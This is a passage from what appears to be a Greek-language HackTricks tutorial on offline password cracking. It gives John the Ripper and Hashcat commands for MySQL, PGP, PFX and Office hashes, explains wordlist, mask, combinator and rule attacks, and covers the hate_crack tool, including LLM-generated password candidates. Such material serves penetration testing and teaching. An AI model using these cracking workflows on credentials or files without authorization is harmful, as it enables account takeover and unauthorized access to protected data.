Άλλο tutorial για BF του LUKS: [http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1](http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1)

### Mysql

```bash
#John hash format
<USERNAME>:$mysqlna$<CHALLENGE>*<RESPONSE>
dbuser:$mysqlna$112233445566778899aabbccddeeff1122334455*73def07da6fba5dcc1b19c918dbd998e0d1f3f9d
```

### Ιδιωτικό κλειδί PGP/GPG

```bash
gpg2john private_pgp.key #This will generate the hash and save it in a file
john --wordlist=/usr/share/wordlists/rockyou.txt ./hash
```

### Cisco

<figure><img src="../images/image (663).png" alt=""><figcaption></figcaption></figure>

### DPAPI Master Key

Χρησιμοποιήστε το [https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py](https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py) και έπειτα το john

### Στήλη προστατευμένη με κωδικό πρόσβασης στο Open Office

Αν έχετε ένα αρχείο xlsx με μια στήλη προστατευμένη με κωδικό πρόσβασης, μπορείτε να καταργήσετε την προστασία της:

- **Ανεβάστε το στο Google Drive** και ο κωδικός πρόσβασης θα αφαιρεθεί αυτόματα
- Για να την **καταργήσετε** **χειροκίνητα**:

```bash
unzip file.xlsx
grep -R "sheetProtection" ./*
# Find something like: <sheetProtection algorithmName="SHA-512"
hashValue="hFq32ZstMEekuneGzHEfxeBZh3hnmO9nvv8qVHV8Ux+t+39/22E3pfr8aSuXISfrRV9UVfNEzidgv+Uvf8C5Tg" saltValue="U9oZfaVCkz5jWdhs9AA8nA" spinCount="100000" sheet="1" objects="1" scenarios="1"/>
# Remove that line and rezip the file
zip -r file.xls .
```

### Πιστοποιητικά PFX

```bash
# From https://github.com/Ridter/p12tool
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt
# From https://github.com/crackpkcs12/crackpkcs12
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```

## Εργαλεία

**Παραδείγματα hash:** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### Hash-identifier

```bash
hash-identifier
> <HASH>
```

### Λίστες λέξεων

- **Rockyou**
- [**Probable-Wordlists**](https://github.com/berzerk0/Probable-Wordlists)
- [**Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - Passwords**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### **Εργαλεία δημιουργίας λιστών λέξεων**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor)**:** Προηγμένο πρόγραμμα δημιουργίας keyboard-walk με παραμετροποιήσιμους βασικούς χαρακτήρες, keymap και διαδρομές.

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### Μεταλλάξεις του John

Διαβάστε το _**/etc/john/john.conf**_ και ρυθμίστε το.

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### Επιθέσεις Hashcat

- **Wordlist attack** (`-a 0`) με rules

Το **Hashcat** περιλαμβάνει ήδη έναν **φάκελο με rules**, αλλά μπορείς να βρεις [**άλλα ενδιαφέροντα rules εδώ**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules).

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### Εξηγήστε και αναλύστε αρχεία κανόνων

Οι κανόνες του Hashcat εκτελούν opcodes από αριστερά προς τα δεξιά. Αυτό διαβάζεται εύκολα λάθος όταν οι ενέργειες εφαρμόζονται στη θέση μηδέν: το `^e ^h ^t` προσθέτει πρώτα το `e`, μετά το `h` και τέλος το `t` στην αρχή, μετατρέποντας έτσι το `password` σε `thepassword`. Οι αντικαταστάσεις είναι συγκρίσεις byte με διάκριση πεζών-κεφαλαίων, επομένως ένας κανόνας όπως ο `sa@` δεν κάνει τίποτα σε ένα κεφαλαίο `A`. Δοκιμάστε άγνωστους κανόνες σε αντιπροσωπευτικές λέξεις βάσης με πεζά, κεφαλαία και μεικτά γράμματα, προτού αφιερώσετε χρόνο GPU σε αυτούς.<sup>[[6]](#references)[[9]](#references)</sup>

Το [HashcatRosetta](https://github.com/bandrel/HashcatRosetta) μπορεί να εμφανίσει κάθε ενδιάμεση υποψήφια λέξη και να συνοψίσει την κατανομή των opcodes σε ένα ολόκληρο αρχείο κανόνων. Οι στατικές καταμετρήσεις των opcodes αποκαλύπτουν αν ένα αρχείο κυρίως προσθέτει χαρακτήρες στο τέλος ή στην αρχή, αντικαθιστά χαρακτήρες ή τους περικόπτει. Δεν αποδεικνύουν ότι ένας κανόνας θα σπάσει έναν κωδικό πρόσβασης, αλλά βοηθούν στην επιλογή ενός συνόλου κανόνων που ταιριάζει στα μοτίβα κωδικών πρόσβασης που έχουν παρατηρηθεί στον πληθυσμό-στόχο.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### Μείωση πλεοναζόντων rules με debug logs

Η debug mode του Hashcat καταγράφει τους μετασχηματισμούς των rules ξεχωριστά από τη συνηθισμένη έξοδο κατάστασης και αποτελεσμάτων. Η mode `4` γράφει `baseword:rule:candidate`· η mode `5` προσθέτει το source wordlist. Ορίζετε πάντα ρητά το `--debug-file`. Διαφορετικά, το Hashcat ανοίγει το `hashcat.debugfile` στον κατάλογο προφίλ του, ενώ η ανακατεύθυνση του stdout καταγράφει τη ροή της κονσόλας αντί για αυτές τις εγγραφές. Τα debug files ανοίγονται σε λειτουργία προσθήκης, επομένως διαγράψτε ή περιστρέψτε ένα παλιό αρχείο πριν από μια νέα μέτρηση και προστατέψτε το, καθώς περιέχει basewords και candidates σε plaintext.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

Χρησιμοποιήστε το `frequency` για να βρείτε τους κανόνες που εφαρμόζονται συχνότερα, το `basewords` για να μετρήσετε την κάλυψη διακριτών εισόδων και το `candidates` για να μετρήσετε τις διακριτές εξόδους. Η κατάταξη των candidates είναι συνήθως το καλύτερο σημείο εκκίνησης για τον περιορισμό τους, επειδή ένας κανόνας που εφαρμόζεται συχνά μπορεί και πάλι να αντιστοιχίζει πολλές εισόδους σε διπλότυπα candidates. Αντιγράψτε τους κανόνες με τη μεγαλύτερη αξία σε ένα μικρότερο αρχείο, εκτελέστε τον ξανά στα hash που απομένουν και συγκρίνετε τις αναφορές μεταξύ των εκτελέσεων. Η λειτουργία `5` δείχνει επίσης αν κάθε αρχικό wordlist προσφέρει χρήσιμα basewords· επιβάλετε την ανάλυση με `--debug-mode 4` ή `--debug-mode 5` όταν οι άνω και κάτω τελείες στα δεδομένα καθιστούν αμφίσημη την αυτόματη ανίχνευση.<sup>[[6]](#references)[[9]](#references)</sup>

- **Wordlist combinator** attack

Είναι δυνατό να **συνδυάσετε 2 wordlists σε 1** με το hashcat.\
Αν η λίστα 1 περιείχε τη λέξη **"hello"** και η δεύτερη περιείχε 2 γραμμές με τις λέξεις **"world"** και **"earth"**, θα δημιουργούνταν οι λέξεις `helloworld` και `helloearth`.

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### Grammar-driven combinator attacks (παράδειγμα με κρυπτογραφημένο Office)

Ένας κωδικός πρόσβασης μπορεί να είναι μεγάλος και να περιέχει πολλές κατηγορίες χαρακτήρων, αλλά να έχει μικρό **effective search space** όταν ακολουθεί μια γνωστή γραμματική. Για ένα κρυπτογραφημένο έγγραφο Office που αποκτήθηκε κατά τη διάρκεια εξουσιοδοτημένης αξιολόγησης, το `office2john.py` εξάγει την εγγραφή επαλήθευσης κωδικού πρόσβασης· έτσι καθίσταται δυνατή η τοπική δοκιμή κωδικών, χωρίς διαδικτυακούς αποκλεισμούς, περιορισμό ρυθμού ή MFA. Δεν παρακάμπτει την κρυπτογράφηση του εγγράφου.<sup>[[2]](#references)[[5]](#references)</sup>

Αφαιρέστε το πεδίο ονόματος αρχείου που προσθέτει το John, ώστε το Hashcat να λάβει μόνο τον επαληθευτή:<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

Επιλέξτε το `-m` από το εξαγόμενο πρόθεμα και όχι από την επέκταση του αρχείου. Το Hashcat αντιστοιχίζει τα `$office$*2007*`, `$office$*2010*` και `$office$*2013*` στις λειτουργίες `9400`, `9500` και `9600`· οι παλαιού τύπου εγγραφές `$oldoffice$0/$1` και `$oldoffice$3/$4` χρησιμοποιούν τις λειτουργίες `9700` και `9800`, αντίστοιχα.<sup>[[3]](#references)</sup>

Αν πληροφορίες από επαναχρησιμοποίηση κωδικών πρόσβασης, πολιτικές, υποδείξεις ή άτομα που γνωρίζουν τον χρήστη αποκαλύπτουν ένα μοτίβο όπως `<word><number><optional !><word>`, δημιουργήστε από τα στοιχεία που μπορούν να απαριθμηθούν ανεξάρτητα το αριστερό λεξικό. Αυτό το παράδειγμα δοκιμάζει αριθμούς από `0` έως `99`· αντικαταστήστε το εύρος και τους μετασχηματισμούς με στοιχεία από την αξιολόγηση.<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

Η λειτουργία επίθεσης `1` του Hashcat προσθέτει κάθε γραμμή του δεξιού λεξικού σε κάθε γραμμή του αριστερού λεξικού, επομένως αρχεία με `L` και `R` γραμμές παράγουν `L × R` υποψήφιες τιμές πριν από την εφαρμογή οποιωνδήποτε κανόνων. Η ακόλουθη εντολή αφορά ειδικά μια εγγραφή legacy `$oldoffice$3/$4`· αλλάξτε τη λειτουργία για άλλες μορφές Office.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

Αυτό το μοτίβο προεπεξεργασίας γενικεύεται και σε άλλες μορφές που επαληθεύονται offline: απαριθμήστε μόνο εύλογες παραλλαγές κεφαλαίων/πεζών, ημερομηνιών, διαχωριστικών, ψηφίων ή σημείων στίξης για ένα στοιχείο και, στη συνέχεια, συνδυάστε το με το υπόλοιπο στοιχείο αντί να επιχειρήσετε brute-force στο ονομαστικό συνολικό μήκος.<sup>[[4]](#references)[[5]](#references)</sup>

- **Mask attack** (`-a 3`)

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### Επικυρώστε τα αρχεία `.hcmask` πριν από την εκτέλεση

Μια κακοσχηματισμένη γραμμή μπορεί να περάσει απαρατήρητη ανάμεσα σε έγκυρες μάσκες, γι’ αυτό επικυρώστε ολόκληρο το αρχείο και το εκτιμώμενο keyspace πριν ξεκινήσετε την επίθεση. Το HashcatRosetta αναφέρει τη γραμμή που προκαλεί το σφάλμα και επιστρέφει μη μηδενική κατάσταση εξόδου αν κάποια μάσκα δεν είναι έγκυρη, καθιστώντας τον έλεγχο κατάλληλο για scripts ή CI.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

Μην κανονικοποιείτε αρχεία mask με γενικούς CSV ή text parsers. Το Hashcat υποστηρίζει custom charsets `?1` έως `?8`, αντιμετωπίζει το `#` ως σχόλιο μόνο όταν είναι το πρώτο byte και αφαιρεί τα backslash escapes σε ένα πέρασμα, πριν ερμηνεύσει τα tokens `?`. Επομένως, τα αρχικά κενά πριν από το `#` αποτελούν δεδομένα mask, ενώ το escaping μπορεί να αλλάξει αν μια ακολουθία ερμηνεύεται ως literal ή ως token charset.<sup>[[6]](#references)[[9]](#references)</sup>

- Wordlist + Mask (`-a 6`) / Mask + Wordlist (`-a 7`) attack

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### Εκτελέσεις Hashcat εκπαιδευμένες στον στόχο με το hate_crack

Το [hate_crack](https://github.com/trustedsec/hate_crack) συντονίζει τοπικές εκτελέσεις του Hashcat αφού έχετε ένα αρχείο hash και γνωρίζετε το mode του Hashcat. Το ίδιο το Hashcat πρέπει να εγκατασταθεί ξεχωριστά. Κάντε clone μαζί με τα submodules, εκτελέστε το `make` και, στη συνέχεια, ξεκινήστε μια διαδραστική συνεδρία· το παράδειγμα mode `1000` αντιστοιχεί σε NTLM και δεν είναι καθολική προεπιλογή. Σε υπάρχοντα clones, εκτελέστε `git submodule update --init --recursive` πριν χρησιμοποιήσετε τις επιλογές PCFG και PRINCE-LING.<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**Μάθε μια γραμματική από ανακτημένα plaintexts.** Εκτέλεσε ένα αρχικό πέρασμα λεξικού/κανόνων και έπειτα εκπαίδευσε το `pcfg_cracker` με plaintexts σχετικά με τον στόχο. Όρισε το `pcfgRuleset` στο `config.json` στο εκπαιδευμένο ruleset και επίλεξε PCFG (μενού `20`) για να διοχετεύσεις πιθανές δομές στο Hashcat ή PRINCE-LING (`21`) για να δημιουργήσεις μια βασική λίστα PRINCE καθοδηγούμενη από γραμματική. Όρισε όρια στους δύο generators με τα `pcfgMaxCandidates` και `pcfgPrinceLingMaxCandidates`· το hate_crack δεν εκπαιδεύει τη γραμματική για λογαριασμό σου. Το PCFG μαθαίνει την πιθανότητα δομών, όπως βασική λέξη συν ψηφία και σύμβολα, σε αντίθεση με τη σταθερή γραμματική στο [παράδειγμα combinator](#grammar-driven-combinator-attacks-encrypted-office-example).<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**Εξήγαγε κανόνες ανάποδα από γνωστούς κωδικούς πρόσβασης.** Το Spoonman (menu `22`) λαμβάνει ένα plaintext corpus, συμπεριλαμβανομένου του μη κενού αρχείου `.out` της τρέχουσας συνεδρίας, και παράγει basewords με πεζά γράμματα μαζί με κανόνες Hashcat που ανασυνθέτουν τους κωδικούς πρόσβασης που παρατηρήθηκαν. Κατατάσσει τους κανόνες με βάση τον αριθμό των κωδικών πρόσβασης του corpus που αναπαράγουν. Ξεκίνα με το επίπεδο κάλυψης 50% και επέκτεινε μόνο αν δικαιολογείται το επιπλέον keyspace· συνδύασε τα basewords που προέκυψαν με άλλες σχετικές wordlists όταν την κάλυψη περιορίζει το stem που λείπει και όχι η μετάλλαξη. Το Hashcat δέχεται το πολύ 31 functions ανά κανόνα, ενώ το αλφάβητο θέσεων του καλύπτει μόνο τους δείκτες `0`–`35`· όταν ένας κωδικός πρόσβασης δεν μπορεί να κωδικοποιηθεί, το Spoonman χρησιμοποιεί ένα κυριολεκτικό baseword και έναν κανόνα no-op. Τα πολύ μεγάλα corpora μπορεί να φτάσουν το όριο του μετρητή που επιβάλλει η περιορισμένη μνήμη του, οπότε έλεγξε την αναφερόμενη κάλυψη αντί να θεωρείς δεδομένη την πλήρη ανασύνθεση. Δες τη [συμπεριφορά των κανόνων Hashcat](#explain-and-profile-rule-files) πριν χρησιμοποιήσεις ανεξάρτητα το αποτέλεσμα.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**Επίλεξε generator ανάλογα με τα διαθέσιμα στοιχεία.** Το OMEN (`13`) εκπαιδεύει ένα μοντέλο μεταβάσεων χαρακτήρων από μια λίστα κωδικών πρόσβασης και απαριθμεί υποψήφιους κωδικούς με σειρά πιθανότητας, με ανώτατο όριο το `omenMaxCandidates`. Αντί γι' αυτό, το Markov brute force (`15`) μπορεί να δημιουργήσει έναν πίνακα `.hcstat2` από τα cracks του τρέχοντος `.out` ή από μια επιλεγμένη λίστα και να δοκιμάσει ένα εύρος αυξανόμενων μηκών. Όταν οι πληροφορίες για τον στόχο είναι κείμενο και όχι κωδικοί πρόσβασης, το N-gram (`16`) τροφοδοτεί ένα corpus, συμπεριλαμβανομένης εισόδου gzip, στο `ngramX.bin`· το προεπιλεγμένο μέγεθος ομάδας είναι τρία. Αυτές είναι εναλλακτικές προσεγγίσεις, όχι τρία αντίγραφα της ίδιας λίστας υποψηφίων.<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**Επέκτεινε μόνο μικρές, εύλογες δεξαμενές.** Το Permutation (`17`) αναδιατάσσει κάθε χαρακτήρα κάθε λέξης εισόδου, οπότε ακόμη και μία λέξη οκτώ χαρακτήρων παράγει `8!` αναδιατάξεις. Το Combipow (`19`) παράγει συνδυασμούς μη κενών υποσυνόλων από μια μικρή δεξαμενή λέξεων passphrase· το `-s` εισάγει κενά και το εργαλείο απορρίπτει περισσότερες από 63 γραμμές εισόδου. Το Combinator (`6`) μπορεί να ενώσει πολλές wordlists με διαχωριστικά μέσω του `--sepFill`· η συνένωση δύο συνηθισμένων λιστών καλύπτεται από το [native Hashcat combinator](#hashcat-attacks) παραπάνω.<sup>[[13]](#references)[[14]](#references)</sup>

**Περιόρισε τις επιθέσεις με βάση τα αποτελέσματα.** Το Fingerprint (`5`) επεκτείνει επαναληπτικά τους κωδικούς πρόσβασης που μόλις αποκρυπτογραφήθηκαν, αυξάνοντας το μήκος των τμημάτων, αντί να επεκτείνει ξανά ολόκληρο το corpus σε κάθε γύρο· το όριο keyspace συνδυασμών παραλείπει ένα υπερβολικά μεγάλο πέρασμα `-a 1`. Το Hybrid (`7`) δοκιμάζει πρώτα φθηνότερους διακοσμητές `?s?d` και κατόπιν ευρύτερες μάσκες προσθήκης στην αρχή/στο τέλος `?a`, με το `hcatHybridMaxRuntime` να θέτει ανώτατο όριο στη διάρκεια εκτέλεσης. Αυτό έχει σημασία επειδή το κόστος ενός hybrid περάσματος ισούται με το μέγεθος της wordlist επί τον χώρο της μάσκας, οπότε μια ευρεία μάσκα σε μεγάλη λίστα μπορεί να ξεπεράσει κατά πολύ τα αρχικά περάσματα.<sup>[[13]](#references)[[14]](#references)</sup>

**Δημιούργησε υποψήφιους κωδικούς από ανακτημένους κωδικούς πρόσβασης με ένα τοπικό LLM.** Αφού ένα αρχικό πέρασμα δημιουργήσει ένα μη κενό `<hashfile>.out`, η επίθεση LLM του hate_crack (main menu `12`, υπομενού **Cracked passwords** `3`) μπορεί να συμπεράνει basewords, έτη, επιθήματα και χρήση κεφαλαίων/πεζών ειδικά για τον στόχο και, στη συνέχεια, να υποβάλει νέους υποψήφιους κωδικούς στο Hashcat. Σε μικρά corpora μπορούν να συμπεριληφθούν ανακτημένα plaintexts στο prompt του μοντέλου· τα μεγαλύτερα corpora συνοψίζονται σε στατιστικά. Έτσι γενικεύονται τα μοτίβα που παρατηρήθηκαν, αντί απλώς να επαναλαμβάνονται οι σταθεροί [κανόνες](#explain-and-profile-rule-files) ή οι [μάσκες](#hashcat-attacks) παραπάνω.<sup>[[13]](#references)[[14]](#references)</sup>

Ρύθμισε στο `.env` του hate_crack ένα τοπικό μοντέλο Ollama που ήδη εξυπηρετεί αιτήματα· το hate_crack δεν κατεβάζει αυτόματα το μοντέλο. Το `OLLAMA_NO_CLOUD=true` απορρίπτει μοντέλα με ετικέτα cloud και διευθύνσεις endpoint εκτός δικτύου. Ένα endpoint localhost από μόνο του δεν αρκεί: το Ollama μπορεί να προωθήσει απομακρυσμένα αιτήματα σε μοντέλο `-cloud`, ενώ τα prompts μπορεί να περιέχουν ανακτημένα plaintexts ή στατιστικά του corpus. Αυτή η ρύθμιση εξακολουθεί να επιτρέπει endpoints σε ιδιωτικά δίκτυα και δεν μπορεί να αποκλείσει έναν proxy μεταφοράς, γι' αυτό επαλήθευσε τη διαδρομή inference πριν στείλεις δεδομένα πελατών.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

Συγκρίνετε την απόδοση των υποψηφίων με φθηνότερες εκτελέσεις rule, mask και εκτελέσεις εκπαιδευμένες στον στόχο, προτού διαθέσετε μεγαλύτερο budget. Το μοντέλο δημιουργεί εικασίες· το Hashcat εξακολουθεί να τις δοκιμάζει έναντι των hashes.<sup>[[13]](#references)[[14]](#references)</sup>

#### Hashcat modes

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Cracking Linux Hashes - αρχείο /etc/shadow

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Παραβίαση Windows Hashes

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

Cracking Hashes σε Κοινές Εφαρμογές

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Μέσα στο GoBruteforcer: προεπιλεγμένες ρυθμίσεις διακομιστών που δημιουργούνται από AI, αδύναμοι κωδικοί πρόσβασης και καμπάνιες εστιασμένες στα crypto](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [John the Ripper: `office2john.py`](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Παραδείγματα hash του Hashcat και modes του Microsoft Office](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Επίθεση combinator του Hashcat](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [Σχεδιασμός κληρονομιάς διαπιστευτηρίων](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [Repository HashcatRosetta](https://github.com/bandrel/HashcatRosetta)
- [7] [Υλοποίηση debug-file του Hashcat](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Βοήθεια γραμμής εντολών του Hashcat](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta: Διαβάζοντας τη Στήλη της Ροζέτας του password cracking](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [Repository και χρήση του PCFG Cracker](https://github.com/lakiw/pcfg_cracker)
- [11] [Repository και οδηγός χρήσης του OMEN](https://github.com/RUB-SysSec/OMEN)
- [12] [Αρχικό issue του Spoonman και σχεδιασμός παραγωγής κανόνων](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [Repository και τεκμηρίωση επιθέσεων του hate_crack](https://github.com/trustedsec/hate_crack)
- [14] [Τι νέο υπάρχει στο hate_crack από την έκδοση 2.0](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [Πολιτική προορισμού LLM του hate_crack](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [Χρήση του bkcrack](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [Εκμάθηση γνωστού plaintext του bkcrack](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
{{#include ../banners/hacktricks-training.md}}
